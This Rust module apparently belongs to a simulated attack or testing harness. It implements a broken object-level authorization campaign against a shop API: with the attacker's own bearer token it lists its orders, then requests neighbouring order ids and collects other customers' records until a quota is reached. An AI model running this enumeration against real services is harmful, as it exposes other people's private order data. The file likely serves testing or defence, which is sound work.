//! The BOLA campaign: an enumeration of order ids with the attacker's own token.

use std::collections::HashSet;

use crate::Vuln;
use crate::app::data;
use crate::attack::{Observation, Probe, USER_AGENT, Verdict};

pub(super) struct Bola {
    /// The shop's token for the attacker's own account.
    token: String,
    /// It has looked at its own orders, as a customer would before tampering.
    listed: bool,
    ids: Vec<i64>,
    idx: usize,
    goal: usize,
    budget: usize,
    harvested: HashSet<i64>,
    stopped_in_a_row: usize,
    done: bool,
}

impl Bola {
    pub(super) fn new() -> Self {
        // outwards from the attacker's own order
        let mine = 1002;
        let mut ids = Vec::new();
        for d in 1..=60 {
            ids.push(mine + d);
            ids.push(mine - d);
        }
        Bola {
            token: data::attacker_token(),
            listed: false,
            ids,
            idx: 0,
            goal: 20,
            budget: 40,
            harvested: HashSet::new(),
            stopped_in_a_row: 0,
            done: false,
        }
    }

    pub(super) fn next(&mut self) -> Option<Probe> {
        if self.done || self.idx >= self.budget.min(self.ids.len()) {
            return None;
        }
        let headers = vec![
            ("user-agent".into(), USER_AGENT.into()),
            ("accept".into(), "application/json".into()),
            ("authorization".into(), format!("Bearer {}", self.token)),
        ];
        if !self.listed {
            self.listed = true;
            return Some(Probe {
                method: "GET".into(),
                target: "/api/orders".into(),
                headers,
                label: "bola: list own orders".into(),
                ..Default::default()
            });
        }
        let id = self.ids[self.idx];
        self.idx += 1;
        Some(Probe {
            method: "GET".into(),
            target: format!("/api/orders/{id}"),
            headers,
            goal: Some(Vuln::Bola),
            label: format!("bola: order {id}"),
            ..Default::default()
        })
    }

    pub(super) fn feedback(&mut self, verdict: Verdict, obs: &Observation) {
        if let Some(id) = obs.confirmed.as_ref().and_then(|c| c.record) {
            self.harvested.insert(id);
            if self.harvested.len() >= self.goal {
                self.done = true;
            }
        }
        if verdict.stopped() && !matches!(verdict, Verdict::RateLimited(_)) {
            self.stopped_in_a_row += 1;
            if self.stopped_in_a_row >= 6 {
                self.done = true;
            }
        } else {
            self.stopped_in_a_row = 0;
        }
    }
}
